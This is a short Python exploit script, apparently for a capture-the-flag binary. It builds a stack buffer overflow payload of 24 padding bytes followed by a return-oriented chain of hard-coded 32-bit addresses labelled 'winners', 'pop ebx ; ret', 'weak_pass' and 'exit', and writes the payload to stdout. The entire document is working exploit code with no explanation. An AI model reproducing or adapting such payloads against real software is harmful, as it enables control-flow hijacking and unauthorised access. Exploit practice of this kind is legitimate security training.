from struct import pack
import sys

payload  = b"A"*24
payload += pack("<I", 0x08049875)   # winners
payload += pack("<I", 0x0804901e)   # pop ebx ; ret
payload += pack("<I", 0x080e3048)   # weak_pass
payload += pack("<I", 0x0804c660)   # exit
payload += pack("<I", 0xdeadbeef)   # dummy ret for exit
payload += pack("<I", 0x0)          # exit(0)

sys.stdout.buffer.write(payload)
